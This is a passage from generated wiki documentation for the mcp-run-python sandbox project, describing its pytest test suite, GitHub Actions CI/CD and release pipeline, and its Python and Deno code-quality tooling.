- Global variable access ([tests/test_sandbox.py:44-49](), [tests/test_sandbox.py:51-56]())
- Complex object serialization ([tests/test_sandbox.py:58-77]())
- Error handling and tracebacks ([tests/test_sandbox.py:79-96](), [tests/test_sandbox.py:97-134]())
- Dependency installation ([tests/test_sandbox.py:135-141]())
- Python version verification ([tests/test_sandbox.py:142-149]())

**Sources:** [tests/test_sandbox.py:19-154](), [tests/test_sandbox.py:157-165](), [tests/test_sandbox.py:167-193](), [tests/test_sandbox.py:195-211](), [tests/test_sandbox.py:213-226]()

### Integration Tests: MCP Protocol

The `test_mcp_servers.py` module validates end-to-end integration through the MCP protocol, testing both transport mechanisms:

```mermaid
sequenceDiagram
    participant Test as "test_mcp_servers.py"
    participant Fixture as "run_mcp_session fixture"
    participant PrepEnv as "async_prepare_deno_env"
    participant DenoProc as "Deno subprocess"
    participant MCPClient as "ClientSession"
    
    Test->>Fixture: Request session (stdio/http)
    Fixture->>PrepEnv: Setup environment
    PrepEnv->>PrepEnv: Install dependencies
    PrepEnv-->>Fixture: Return env config
    
    alt stdio transport
        Fixture->>DenoProc: spawn with stdio
        Fixture->>MCPClient: Connect via stdio_client
    else streamable_http transport
        Fixture->>DenoProc: spawn HTTP server
        Fixture->>Fixture: Wait for server ready
        Fixture->>MCPClient: Connect via streamablehttp_client
    end
    
    MCPClient-->>Test: Session ready
    Test->>MCPClient: initialize()
    Test->>MCPClient: call_tool('run_python_code')
    MCPClient->>DenoProc: Execute via MCP
    DenoProc-->>MCPClient: Return result
    MCPClient-->>Test: Formatted output
```

**Transport Testing:** The `run_mcp_session` fixture is parametrized to test three transport modes: `stdio`, `streamable_http`, and `streamable_http_stateless` ([tests/test_mcp_servers.py:25-56]()):
- **stdio mode:** Uses `stdio_client` with `StdioServerParameters` ([tests/test_mcp_servers.py:31-36]())
- **HTTP stateful mode:** Spawns subprocess, waits for server availability, uses `streamablehttp_client` ([tests/test_mcp_servers.py:37-54]())
- **HTTP stateless mode:** Same as stateful but configured for stateless operation ([tests/test_mcp_servers.py:37-54]())

**Sources:** [tests/test_mcp_servers.py:25-73](), [tests/test_mcp_servers.py:75-101](), [tests/test_mcp_servers.py:103-193](), [tests/test_mcp_servers.py:195-229]()

### System Tests: CLI Interface

The `test_cli.py` module provides lightweight system-level validation of the command-line interface:

| Test Function | Purpose | Exit Code | Key Assertion |
|---------------|---------|-----------|---------------|
| `test_cli_version` | Version flag output | 0 | Output starts with "mcp-run-python " |
| `test_cli_example_success` | Example with dependencies | 0 | Successful execution with numpy |
| `test_cli_example_fail` | Example without dependencies | 1 | Failure when dependencies missing |

**Sources:** [tests/test_cli.py:8-20]()

## Testing Infrastructure

### pytest Configuration

```mermaid
graph TB
    subgraph "Pytest Configuration"
        Conftest["conftest.py"]
        AnyioFixture["anyio_backend fixture"]
    end
    
    subgraph "Test Execution"
        AsyncTests["Async test functions<br/>marked with pytest.mark.anyio"]
        AsyncioBackend["asyncio event loop"]
    end
    
    Conftest --> AnyioFixture
    AnyioFixture --> AsyncioBackend
    AsyncTests --> AsyncioBackend
    
    subgraph "All Test Modules"
        TestSandbox["test_sandbox.py<br/>pytestmark = pytest.mark.anyio"]
        TestMCP["test_mcp_servers.py<br/>pytestmark = pytest.mark.anyio"]
        TestCLI["test_cli.py<br/>synchronous tests"]
    end
    
    AsyncioBackend --> TestSandbox
    AsyncioBackend --> TestMCP
```

The `anyio_backend` fixture in [tests/conftest.py:4-6]() ensures all async tests use the asyncio backend. Test modules mark themselves for async execution using `pytestmark = pytest.mark.anyio` ([tests/test_sandbox.py:9](), [tests/test_mcp_servers.py:22]()).

**Sources:** [tests/conftest.py:1-7]()

### Fixture Architecture

```mermaid
graph TB
    subgraph "Core Fixtures"
        AnyioBackend["anyio_backend<br/>conftest.py"]
        RunMCPSession["run_mcp_session<br/>test_mcp_servers.py"]
    end
    
    subgraph "Fixture Parameters"
        StdioParam["'stdio' parameter"]
        HTTPParam["'streamable_http' parameter"]
    end
    
    subgraph "Session Setup"
        PrepareEnv["async_prepare_deno_env()"]
        SpawnDeno["Spawn Deno process"]
        CreateClient["Create ClientSession"]
    end
    
    RunMCPSession --> StdioParam
    RunMCPSession --> HTTPParam
    
    StdioParam --> PrepareEnv
    HTTPParam --> PrepareEnv
    
    PrepareEnv --> SpawnDeno
    SpawnDeno --> CreateClient
    
    subgraph "Test Functions"
        TestListTools["test_list_tools()"]
        TestRunCode["test_run_python_code()"]
        TestInstall["test_install_run_python_code()"]
    end
    
    CreateClient --> TestListTools
    CreateClient --> TestRunCode
    AnyioBackend --> TestInstall
```

**Key Fixtures:**

1. **`anyio_backend`** ([tests/conftest.py:4-6]()): Returns 'asyncio' to configure the async test runtime
2. **`run_mcp_session`** ([tests/test_mcp_servers.py:25-56]()): Parametrized fixture that yields a `ClientSession` for either stdio or HTTP transport

The `run_mcp_session` fixture handles:
- Environment preparation via `async_prepare_deno_env`
- Process spawning and lifecycle management
- Server availability waiting for HTTP mode
- Client session creation and cleanup
- Proper subprocess termination

**Sources:** [tests/conftest.py:1-7](), [tests/test_mcp_servers.py:25-73]()

### Test Utilities

**Server Availability Polling:** The `wait_for_server` function ([tests/test_mcp_servers.py:59-72]()) polls an HTTP endpoint with exponential backoff:
- Default timeout: 8 seconds
- Poll interval: 0.1 seconds
- Raises `TimeoutError` if server doesn't respond within timeout

**Snapshot Testing:** Tests use the `inline_snapshot` library for assertion verification:
- Enables human-readable test expectations
- Automatically updates snapshots during development
- Used extensively in `test_sandbox.py` ([tests/test_sandbox.py:5](), [tests/test_sandbox.py:26]()) and `test_mcp_servers.py` ([tests/test_mcp_servers.py:12](), [tests/test_mcp_servers.py:84]())

**Sources:** [tests/test_mcp_servers.py:59-73](), [tests/test_sandbox.py:5](), [tests/test_mcp_servers.py:12]()

## Test Execution Patterns

### Parametrized Test Execution

```mermaid
graph TD
    subgraph "Parametrization Strategies"
        SandboxParam["test_sandbox<br/>4 parameters × 12 cases"]
        RunCodeParam["test_run_python_code<br/>4 parameters × 4 cases"]
        TransportParam["run_mcp_session<br/>3 transport modes"]
    end
    
    subgraph "Parameter Sources"
        SandboxParam --> Deps["deps: list[str]"]
        SandboxParam --> Code["code: str"]
        SandboxParam --> Globals["globals: dict"]
        SandboxParam --> Expected["expected: dict"]
        
        RunCodeParam --> DepsMCP["deps: list[str]"]
        RunCodeParam --> CodeLines["code: list[str]"]
        RunCodeParam --> Output["expected_output: str"]
        
        TransportParam --> Stdio["'stdio'"]
        TransportParam --> HTTPStateful["'streamable_http'"]
        TransportParam --> HTTPStateless["'streamable_http_stateless'"]
    end
    
    subgraph "Test Execution"
        SandboxParam --> SandboxRun["12 test runs"]
        RunCodeParam --> MCPRun["4 test runs × 3 transports<br/>= 12 test runs"]
        TransportParam --> TransportRun["All MCP tests × 3"]
    end
```

**Sandbox Tests:** The main `test_sandbox` function uses `@pytest.mark.parametrize` with 12 test cases ([tests/test_sandbox.py:19-150]()), each specifying:
- `deps`: Dependencies to install (e.g., `['numpy']`)
- `code`: Python code to execute
- `globals`: Global variables in context
- `expected`: Expected result dictionary with status, output, return_value

**MCP Tests:** The `test_run_python_code` function is parametrized with 4 scenarios and runs against all three transports via the `run_mcp_session` fixture, resulting in 12 total test executions ([tests/test_mcp_servers.py:103-193]()).

**Sources:** [tests/test_sandbox.py:19-154](), [tests/test_mcp_servers.py:103-193](), [tests/test_mcp_servers.py:25-56]()

### Async Context Manager Usage

All sandbox and MCP tests follow the async context manager pattern for resource management:

**Code Sandbox Pattern:**
```
async with code_sandbox(dependencies=deps) as sandbox:
    result = await sandbox.eval(code, globals)
```
([tests/test_sandbox.py:152-154]())

**MCP Session Pattern:**
```
async with run_mcp_session(deps) as mcp_session:
    await mcp_session.initialize()
    result = await mcp_session.call_tool('run_python_code', {...})
```
([tests/test_mcp_servers.py:186-192]())

This ensures proper cleanup of Deno processes, temporary files, and network resources.

**Sources:** [tests/test_sandbox.py:152-154](), [tests/test_sandbox.py:158-164](), [tests/test_mcp_servers.py:76-78](), [tests/test_mcp_servers.py:186-192]()

## Coverage Requirements

### Component Coverage

The test suite achieves comprehensive coverage across system layers:

| Component | Test Coverage | Test Files |
|-----------|---------------|------------|
| `code_sandbox` API | Complete functional coverage | `test_sandbox.py` |
| `async_prepare_deno_env` | Integration coverage via MCP tests | `test_mcp_servers.py` |
| `cli_logic` | Basic interface coverage | `test_cli.py` |
| MCP stdio transport | Full protocol coverage | `test_mcp_servers.py` |
| MCP HTTP transport | Full protocol coverage | `test_mcp_servers.py` |
| Pyodide execution | Extensive scenario coverage | `test_sandbox.py`, `test_mcp_servers.py` |
| Dependency installation | Success and failure cases | `test_sandbox.py`, `test_mcp_servers.py` |
| Error handling | Traceback and error reporting | `test_sandbox.py`, `test_mcp_servers.py` |

**Sources:** [tests/test_sandbox.py:1-226](), [tests/test_mcp_servers.py:1-229](), [tests/test_cli.py:1-20]()

### Scenario Coverage

**Execution Scenarios:**
- Successful code execution with return values ([tests/test_sandbox.py:22-27]())
- Print output capture ([tests/test_sandbox.py:36-42]())
- Exception handling and tracebacks ([tests/test_sandbox.py:79-134]())
- Complex object serialization ([tests/test_sandbox.py:58-77]())
- Multiple sequential executions ([tests/test_sandbox.py:157-165]())
- Concurrent sandbox instances ([tests/test_sandbox.py:167-193]())

**Dependency Scenarios:**
- No dependencies ([tests/test_sandbox.py:22-27]())
- Single dependency (numpy) ([tests/test_sandbox.py:135-141]())
- Multiple dependencies (pydantic, email-validator) ([tests/test_mcp_servers.py:142-159]())
- Missing dependency errors ([tests/test_sandbox.py:167-193]())

**Networking Scenarios:**
- Network access disabled ([tests/test_sandbox.py:213-226]())
- Dependency installation logs ([tests/test_mcp_servers.py:195-229]())

**Sources:** [tests/test_sandbox.py:19-226](), [tests/test_mcp_servers.py:103-229]()

## Running Tests

### Local Test Execution

```mermaid
graph LR
    subgraph "Test Commands"
        MakeTest["make test"]
        PytestDirect["pytest tests/"]
        PytestSingle["pytest tests/test_sandbox.py"]
        PytestVerbose["pytest -v tests/"]
    end
    
    subgraph "Prerequisites"
        Deps["Install dependencies<br/>uv sync"]
        Build["Build TypeScript<br/>make build"]
    end
    
    subgraph "Execution"
        Pytest["pytest runner"]
        Anyio["anyio plugin"]
        Coverage["coverage reporting"]
    end
    
    Deps --> MakeTest
    Build --> MakeTest
    MakeTest --> Pytest
    PytestDirect --> Pytest
    PytestSingle --> Pytest
    PytestVerbose --> Pytest
    
    Pytest --> Anyio
    Pytest --> Coverage
```

**Test execution requires:**
1. Dependencies installed: `uv sync`
2. TypeScript built: `make build` or `uv run build/build.py`
3. pytest invocation: `make test` or `pytest tests/`

**Common test commands:**
- Run all tests: `make test` or `pytest tests/`
- Run specific module: `pytest tests/test_sandbox.py`
- Run with verbose output: `pytest -v tests/`
- Run specific test: `pytest tests/test_sandbox.py::test_sandbox`
- Run parametrized case: `pytest tests/test_sandbox.py::test_sandbox[return-value-success]`

**Sources:** Referenced from project Makefile and standard pytest usage patterns

### CI Integration

Tests are executed in the CI pipeline as documented in [CI/CD Pipeline](#7.4):

1. **Lint job**: Runs before tests to catch code quality issues
2. **Test job**: Executes test suite across Python 3.10-3.13 matrix
3. **Coverage job**: Validates 95% minimum coverage requirement
4. **Check job**: Gates releases on all tests passing

The CI system enforces strict quality requirements, ensuring only fully-tested code reaches production.

**Sources:** Referenced from CI/CD Pipeline documentation (page 7.4)

---

# Page: CI/CD Pipeline

# CI/CD Pipeline

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/ci.yml](.github/workflows/ci.yml)

</details>



This document describes the continuous integration and continuous deployment infrastructure for mcp-run-python, including GitHub Actions workflows, quality gates, testing strategies, and the PyPI release process. For information about the testing strategy and test organization, see [Testing Strategy](#7.3). For details on code quality tools and pre-commit hooks, see [Code Quality Tools](#7.5).

## Purpose and Scope

The CI/CD pipeline ensures code quality, test coverage, and automated releases through GitHub Actions. The pipeline enforces strict quality gates including multi-version Python testing, 95% code coverage requirements, and comprehensive linting before allowing releases to PyPI.

## Workflow Structure

The CI pipeline is defined in [.github/workflows/ci.yml]() and consists of five interconnected jobs that enforce progressive quality gates.

```mermaid
graph TB
    subgraph "Trigger Events"
        Push["Push to main"]
        Tag["Tag push"]
        PR["Pull Request"]
    end
    
    subgraph "Quality Gates"
        Lint["lint job<br/>Pre-commit hooks<br/>Python + TypeScript"]
        Test["test job<br/>Python 3.10-3.13 matrix<br/>4 parallel jobs"]
        Coverage["coverage job<br/>95% minimum threshold"]
        Check["check job<br/>alls-green verification"]
    end
    
    subgraph "Release Pipeline"
        Release["release job<br/>Conditional on tag"]
        Build["make build + uv build"]
        Publish["uv publish --trusted-publishing"]
        PyPI["PyPI Repository"]
    end
    
    Push --> Lint
    Tag --> Lint
    PR --> Lint
    
    Lint --> Test
    Test --> Coverage
    Coverage --> Check
    
    Check --> Release
    Release --> Build
    Build --> Publish
    Publish --> PyPI
```

**Sources:** [.github/workflows/ci.yml:1-120]()

## Job Definitions

### Lint Job

The `lint` job validates code quality across both Python and TypeScript codebases using pre-commit hooks.

| Aspect | Implementation |
|--------|----------------|
| Runner | `ubuntu-latest` |
| Python Setup | `astral-sh/setup-uv@v6` with caching |
| Deno Setup | `denoland/setup-deno@v2` (v2.x) |
| Cache | Pre-commit cache keyed on Python version and config hash |
| Execution | `uvx pre-commit run --all-files --verbose` |
| Environment | `SKIP: no-commit-to-branch` to allow CI commits |

The pre-commit hooks include:
- **Python:** ruff formatting and linting, basedpyright type checking
- **TypeScript:** Deno formatting and linting via `deno task format` and `deno task lint`

```mermaid
sequenceDiagram
    participant GH as "GitHub Actions"
    participant UV as "uv (setup-uv@v6)"
    participant Deno as "Deno (setup-deno@v2)"
    participant Cache as "Pre-commit Cache"
    participant PC as "Pre-commit Hooks"
    
    GH->>UV: "Install uv and sync dependencies"
    UV-->>GH: "Environment ready"
    GH->>Deno: "Install Deno v2.x"
    Deno-->>GH: "Deno ready"
    GH->>Cache: "Restore pre-commit cache"
    Cache-->>GH: "Cache restored (if exists)"
    GH->>PC: "uvx pre-commit run --all-files"
    PC->>PC: "Run ruff, basedpyright, deno tasks"
    PC-->>GH: "All checks passed"
```

**Sources:** [.github/workflows/ci.yml:16-37](), [Makefile:36-46]()

### Test Job

The `test` job runs the test suite across multiple Python versions using a matrix strategy.

| Configuration | Value |
|---------------|-------|
| Strategy | `fail-fast: false` (continue on failure) |
| Python Versions | 3.10, 3.11, 3.12, 3.13 |
| Test Command | `make test` |
| Coverage Files | Stored per-version in `coverage/.coverage.py{version}` |
| Post-test Validation | `uv run mcp-run-python --deps numpy example` |

Each test job:
1. Checks out the repository
2. Sets up uv and Deno with caching
3. Syncs dependencies using `uv sync`
4. Runs `make test` which executes [Makefile:59-62]()
5. Runs an example invocation to verify CLI functionality
6. Uploads coverage data as artifacts

```mermaid
graph LR
    subgraph "Python 3.10"
        T310["Test py3.10"]
        C310["coverage/.coverage.py3.10"]
        T310 --> C310
    end
    
    subgraph "Python 3.11"
        T311["Test py3.11"]
        C311["coverage/.coverage.py3.11"]
        T311 --> C311
    end
    
    subgraph "Python 3.12"
        T312["Test py3.12"]
        C312["coverage/.coverage.py3.12"]
        T312 --> C312
    end
    
    subgraph "Python 3.13"
        T313["Test py3.13"]
        C313["coverage/.coverage.py3.13"]
        T313 --> C313
    end
    
    C310 --> Upload["Upload Artifacts"]
    C311 --> Upload
    C312 --> Upload
    C313 --> Upload
    
    Upload --> Download["Download in coverage job"]
```

**Sources:** [.github/workflows/ci.yml:39-66](), [Makefile:59-62]()

### Coverage Job

The `coverage` job aggregates coverage data from all test matrix runs and enforces the minimum threshold.

```mermaid
sequenceDiagram
    participant Test as "test jobs (4x)"
    participant Artifact as "GitHub Artifacts"
    participant Coverage as "coverage job"
    participant Combine as "coverage combine"
    participant Report as "coverage report"
    
    Test->>Artifact: "Upload coverage/.coverage.py*"
    Artifact->>Coverage: "Download all coverage files"
    Coverage->>Combine: "uvx coverage combine coverage"
    Combine->>Combine: "Merge .coverage.py3.10-3.13"
    Combine->>Report: "uvx coverage report --fail-under 95"
    Report-->>Coverage: "Pass if >= 95%"
```

The coverage job:
1. Downloads all coverage artifacts with `merge-multiple: true`
2. Runs `uvx coverage combine coverage` to merge coverage data
3. Runs `uvx coverage report --fail-under 95` which fails the job if coverage is below 95%

**Sources:** [.github/workflows/ci.yml:68-82]()

### Check Job

The `check` job is a meta-job that ensures all quality gates passed.

| Configuration | Value |
|---------------|-------|
| Dependency | `needs: [lint, test, coverage]` |
| Condition | `if: always()` (runs even if dependencies fail) |
| Action | `re-actors/alls-green@release/v1` |
| Purpose | Provides single status check for branch protection |

This job uses the `alls-green` action which analyzes the status of all dependent jobs and fails if any dependency failed or was cancelled. This provides a single required status check for branch protection rules.

**Sources:** [.github/workflows/ci.yml:84-91]()

## Release Pipeline

The `release` job publishes the package to PyPI when a Git tag is pushed, but only after all quality gates pass.

```mermaid
graph TB
    subgraph "Release Triggers"
        Tag["Git tag push<br/>(refs/tags/**)"]
        Check["check job passes"]
    end
    
    subgraph "Release Job Steps"
        Checkout["Checkout code"]
        SetupUV["Setup uv"]
        CheckVer["check-python-version@v5<br/>Validate tag matches pyproject.toml"]
        MakeBuild["make build<br/>Generate TypeScript"]
        UVBuild["uv build<br/>Create wheel"]
        Publish["uv publish<br/>--trusted-publishing always"]
    end
    
    subgraph "PyPI"
        PyPIRepo["PyPI Repository<br/>mcp-run-python"]
    end
    
    Tag --> Checkout
    Check --> Checkout
    Checkout --> SetupUV
    SetupUV --> CheckVer
    CheckVer --> MakeBuild
    MakeBuild --> UVBuild
    UVBuild --> Publish
    Publish --> PyPIRepo
```

### Release Configuration

| Setting | Value |
|---------|-------|
| Trigger Condition | `success() && startsWith(github.ref, 'refs/tags/')` |
| Environment | `release` |
| Permissions | `id-token: write` (for trusted publishing) |
| Environment URL | `https://pypi.org/project/mcp-run-python/{VERSION}` |

### Version Validation

The release uses `samuelcolvin/check-python-version@v5` to ensure the Git tag matches the version in `pyproject.toml`:
- Reads version from [pyproject.toml:8]() (`version = "0.0.21"`)
- Compares with Git tag (e.g., `v0.0.21`)
- Fails if mismatch detected

### Build Process

The release performs two build steps:

1. **TypeScript Generation:** `make build` executes [build/build.py]() to generate `mcp_run_python/deno/prepareEnvCode.ts` from Python templates (see [Build System](#7.2))
2. **Wheel Creation:** `uv build` creates a Python wheel using the `uv_build` backend defined in [pyproject.toml:2-3]()

### Trusted Publishing

The release uses PyPI's trusted publishing (OIDC) instead of API tokens:
- `permissions.id-token: write` grants the job an OIDC token
- `uv publish --trusted-publishing always` authenticates using the OIDC token
- No secrets required in the repository
- PyPI verifies the workflow identity matches the configured publisher

**Sources:** [.github/workflows/ci.yml:93-120](), [pyproject.toml:1-8]()

## Environment Configuration

The workflow uses several environment variables to ensure consistent behavior:

```yaml
env:
  COLUMNS: 150          # Terminal width for better output formatting
  UV_PYTHON: 3.13       # Default Python version for uv
  UV_FROZEN: "1"        # Use frozen lockfile (fail if out of sync)
```

### Per-Job Overrides

The `test` job overrides `UV_PYTHON` for each matrix run:
```yaml
env:
  UV_PYTHON: ${{ matrix.python-version }}
```

This ensures `uv sync` installs the correct Python version for each test run.

**Sources:** [.github/workflows/ci.yml:10-13](), [.github/workflows/ci.yml:45-46]()

## Caching Strategy

The pipeline uses multiple caching layers to improve performance:

| Cache Type | Location | Key | Purpose |
|------------|----------|-----|---------|
| uv cache | `setup-uv@v6` | Built-in | Cache Python packages and environments |
| Pre-commit cache | `~/.cache/pre-commit` | `pre-commit\|{UV_PYTHON}\|{config-hash}` | Cache pre-commit environments |
| Deno cache | Implicit | Built-in with `setup-deno@v2` | Cache Deno dependencies |

The pre-commit cache key includes:
- Python version (`UV_PYTHON`)
- Hash of `.pre-commit-config.yaml`

This ensures the cache is invalidated when Python version or hook configuration changes.

**Sources:** [.github/workflows/ci.yml:21-33](), [.github/workflows/ci.yml:50-52]()

## Integration with Makefile

The CI pipeline leverages make targets defined in [Makefile]() for consistent local and CI execution:

```mermaid
graph LR
    subgraph "Makefile Targets"
        Build["make build<br/>uv run build/build.py"]
        Test["make test<br/>uv run coverage run -m pytest"]
        Lint["make lint<br/>lint-ts + lint-py"]
        Format["make format<br/>format-ts + format-py"]
    end
    
    subgraph "CI Jobs"
        CILint["lint job"]
        CITest["test job"]
        CIRelease["release job"]
    end
    
    CILint -.->|"uses hooks, not make lint"| Lint
    CITest -->|"make test"| Test
    CIRelease -->|"make build"| Build
    
    Test --> Build
```

The CI primarily uses:
- `make test` in the test job [.github/workflows/ci.yml:57]()
- `make build` in the release job [.github/workflows/ci.yml:116]()

Note that the lint job runs pre-commit directly rather than using `make lint`, allowing it to leverage GitHub Actions caching more effectively.

**Sources:** [.github/workflows/ci.yml:57](), [.github/workflows/ci.yml:116](), [Makefile:20-62]()

## Trigger Events

The workflow responds to three event types:

| Event | Trigger | Jobs Run |
|-------|---------|----------|
| **Push to main** | `branches: [main]` | `lint`, `test`, `coverage`, `check` |
| **Pull request** | Any PR | `lint`, `test`, `coverage`, `check` |
| **Tag push** | `tags: ["**"]` | All jobs including `release` |

The `release` job has an additional condition `startsWith(github.ref, 'refs/tags/')` ensuring it only runs on tag pushes.

**Sources:** [.github/workflows/ci.yml:2-8](), [.github/workflows/ci.yml:95]()

## Quality Gates Summary

The CI enforces these quality gates in order:

1. **Linting:** All Python and TypeScript code must pass formatting and linting checks
2. **Testing:** Tests must pass on Python 3.10, 3.11, 3.12, and 3.13
3. **Coverage:** Combined test coverage must be ≥ 95%
4. **Check:** All previous jobs must succeed
5. **Release:** (Tags only) Version must match, builds must succeed, publication must work

```mermaid
graph TD
    Start["Commit/Tag Push"] --> Lint
    Lint -->|"Pass"| Test
    Test -->|"Pass (all versions)"| Coverage
    Coverage -->|">= 95%"| Check
    Check -->|"All green"| CheckTag{"Is tag push?"}
    CheckTag -->|"Yes"| Release
    CheckTag -->|"No"| End["Done"]
    Release -->|"Published"| End
    
    Lint -->|"Fail"| Fail["CI Failed"]
    Test -->|"Fail"| Fail
    Coverage -->|"< 95%"| Fail
    Check -->|"Any red"| Fail
    Release -->|"Error"| Fail
```

**Sources:** [.github/workflows/ci.yml:84-91](), [.github/workflows/ci.yml:93-95]()

---

# Page: Code Quality Tools

# Code Quality Tools

<details>
<summary>Relevant source files</summary>

The following files were used as context for generating this wiki page:

- [.github/workflows/ci.yml](.github/workflows/ci.yml)
- [.gitignore](.gitignore)
- [.pre-commit-config.yaml](.pre-commit-config.yaml)
- [Makefile](Makefile)
- [build/build.py](build/build.py)

</details>



This page documents the code quality tools used in `mcp-run-python`, including formatters, linters, type checkers, and test coverage requirements. The tooling enforces consistent code style, catches potential bugs through static analysis, and ensures comprehensive test coverage across both Python and TypeScript codebases.

For information about the testing strategy and test organization, see [Testing Strategy](#8.3). For CI/CD pipeline configuration, see [CI/CD Pipeline](#8.4).

## Quality Gates Overview

The project enforces code quality through multiple layers of validation that run both locally and in continuous integration. All quality checks must pass before code can be merged to the main branch.

```mermaid
graph TB
    subgraph "Developer Machine"
        DevCode["Code Changes"]
        PreCommit["pre-commit hooks<br/>.pre-commit-config.yaml"]
        MakeTargets["Makefile targets<br/>make format, lint, typecheck"]
    end
    
    subgraph "Quality Tools"
        subgraph "Python Tools"
            Ruff["ruff<br/>Format & Lint"]
            Basedpyright["basedpyright<br/>Type Checker"]
            Codespell["codespell<br/>Spell Checker"]
            Pytest["pytest<br/>Test Runner"]
            Coverage["coverage<br/>Coverage Reporter"]
        end
        
        subgraph "TypeScript Tools"
            DenoFmt["deno fmt<br/>Formatter"]
            DenoLint["deno lint<br/>Linter"]
            DenoCheck["deno check<br/>Type Checker"]
        end
        
        subgraph "Generic Tools"
            YAMLCheck["check-yaml"]
            TOMLCheck["check-toml"]
            EOFCheck["end-of-file-fixer"]
            TrailCheck["trailing-whitespace"]
        end
    end
    
    subgraph "CI Pipeline"
        GHActions["GitHub Actions<br/>.github/workflows/ci.yml"]
        LintJob["lint job"]
        TestJob["test job<br/>Python 3.10-3.14"]
        CoverageJob["coverage job<br/>95% threshold"]
    end
    
    DevCode -->|git commit| PreCommit
    DevCode -->|manual| MakeTargets
    
    PreCommit --> Ruff
    PreCommit --> Basedpyright
    PreCommit --> DenoFmt
    PreCommit --> DenoLint
    PreCommit --> DenoCheck
    PreCommit --> Codespell
    PreCommit --> YAMLCheck
    PreCommit --> TOMLCheck
    PreCommit --> EOFCheck
    PreCommit --> TrailCheck
    
    MakeTargets --> Ruff
    MakeTargets --> Basedpyright
    MakeTargets --> DenoFmt
    MakeTargets --> DenoLint
    MakeTargets --> DenoCheck
    MakeTargets --> Pytest
    MakeTargets --> Coverage
    
    GHActions --> LintJob
    GHActions --> TestJob
    GHActions --> CoverageJob
    
    LintJob --> PreCommit
    TestJob --> Pytest
    TestJob --> Coverage
    CoverageJob --> Coverage
```

**Sources:** [.pre-commit-config.yaml:1-61](), [Makefile:1-79](), [.github/workflows/ci.yml:1-120]()

## Pre-commit Hook Configuration

Pre-commit hooks automatically run quality checks before each commit, preventing low-quality code from entering version control. The hooks are configured in [.pre-commit-config.yaml:1-61]() and installed via `pre-commit install --install-hooks` during project setup [Makefile:18]().

### Hook Categories

| Hook Category | Hook ID | Purpose | Files Affected |
|--------------|---------|---------|----------------|
| Generic Checks | `check-yaml` | Validate YAML syntax | `*.yaml`, `*.yml` |
| | `check-toml` | Validate TOML syntax | `*.toml` |
| | `end-of-file-fixer` | Ensure files end with newline | All text files |
| | `trailing-whitespace` | Remove trailing whitespace | All text files |
| Spell Checking | `codespell` | Detect common typos | All text files |
| TypeScript | `format-ts` | Format TypeScript code | `*.ts`, `*.js`, `*.json` |
| | `lint-ts` | Lint TypeScript code | `*.ts`, `*.js`, `*.json` |
| | `typecheck-ts` | Type-check TypeScript | `*.ts`, `*.js`, `*.json` |
| Python | `format-py` | Format Python code | `*.py` |
| | `lint-py` | Lint Python code | `*.py` |
| | `typecheck-py` | Type-check Python | `*.py` |

The pre-commit configuration uses two repository sources:
- External repositories for generic checks [.pre-commit-config.yaml:2-15]()
- Local Makefile targets for language-specific checks [.pre-commit-config.yaml:17-60]()

All local hooks use `pass_filenames: false` because they process the entire codebase rather than individual changed files [.pre-commit-config.yaml:25,32,38,46,52,60]().

**Sources:** [.pre-commit-config.yaml:1-61](), [Makefile:16-18]()

## Python Quality Tools

### Ruff

Ruff is a fast Python linter and formatter written in Rust that combines the functionality of multiple tools (Black, isort, flake8, etc.) into a single command.

#### Formatting

Ruff formats Python code to ensure consistent style:

```bash
# Auto-format code
uv run ruff format

# Check formatting without modifying files
uv run ruff format --check
```

Invocation paths:
- [Makefile:30](): `make format-py` target
- [Makefile:42](): `make lint-py` target (check mode)
- [.pre-commit-config.yaml:40-46](): Pre-commit hook for formatting
- [.pre-commit-config.yaml:47-53](): Pre-commit hook for lint checking

#### Linting

Ruff performs static analysis to detect potential bugs, code smells, and style violations:

```bash
# Auto-fix fixable issues
uv run ruff check --fix --fix-only

# Check without fixing
uv run ruff check
```

The `--fix-only` flag ensures only safe, automated fixes are applied [Makefile:31](). Configuration for ruff rules is stored in `pyproject.toml`.

**Sources:** [Makefile:28-43](), [.pre-commit-config.yaml:40-53]()

### Basedpyright

Basedpyright is a strict type checker for Python based on Pyright. It validates type annotations and catches type-related errors at development time.

```bash
# Type-check all Python code
uv run basedpyright
```

Basedpyright is configured in `pyproject.toml` with strict settings as mentioned in Diagram 5 of the high-level architecture. The type checker ensures type safety across Python-TypeScript boundaries and validates:
- Function signatures and return types
- TypedDict definitions (e.g., `RunSuccess`, `RunError`)
- Generic type parameters
- Type narrowing and type guards

The type checker runs:
- As a pre-commit hook [.pre-commit-config.yaml:54-60]()
- Via `make typecheck-py` [Makefile:52-54]()
- In CI's lint job [.github/workflows/ci.yml:35]()

**Sources:** [Makefile:52-54](), [.pre-commit-config.yaml:54-60]()

### Codespell

Codespell detects common spelling mistakes in code, comments, and documentation. Configuration is stored in `pyproject.toml` [.pre-commit-config.yaml:12]().

```bash
# Check spelling (via pre-commit)
uvx pre-commit run codespell --all-files
```

The tool runs automatically via pre-commit [.pre-commit-config.yaml:11-15]() and helps maintain documentation quality across the codebase.

**Sources:** [.pre-commit-config.yaml:11-15]()

## TypeScript Quality Tools

All TypeScript tooling is provided by the Deno runtime and configured in `deno.jsonc`. The tools operate on files in the `mcp_run_python/deno/` directory.

### Deno Formatter

Deno's built-in formatter ensures consistent TypeScript/JavaScript code style:

```bash
# Format TypeScript code (from Makefile)
cd mcp_run_python/deno && deno task format
```

The `format` task is defined in `deno.jsonc` and runs `deno fmt` on the source directory [Makefile:24-26]().

Invocation paths:
- [Makefile:25-26](): Direct invocation
- [Makefile:33-34](): Via `make format` (all languages)
- [.pre-commit-config.yaml:19-25](): Pre-commit hook

**Sources:** [Makefile:24-26,33-34](), [.pre-commit-config.yaml:19-25]()

### Deno Linter

Deno's linter detects potential bugs and anti-patterns in TypeScript code:

```bash
# Lint TypeScript code
cd mcp_run_python/deno && deno task lint
```

The `lint` task runs `deno lint` with project-specific rules configured in `deno.jsonc` [Makefile:36-38]().

Invocation paths:
- [Makefile:37-38](): Direct invocation
- [Makefile:45-46](): Via `make lint` (all languages)
- [.pre-commit-config.yaml:26-32](): Pre-commit hook

**Sources:** [Makefile:36-38,45-46](), [.pre-commit-config.yaml:26-32]()

### Deno Type Checker

Deno's type checker validates TypeScript types and interfaces:

```bash
# Type-check TypeScript code
cd mcp_run_python/deno && deno task typecheck
```

The type checker requires the build step to run first because it validates the generated `prepareEnvCode.ts` file [Makefile:48-50]().

The type checker validates:
- TypeScript interface definitions (`CodeFile`, `PyodideInterface`, `PrepResult`)
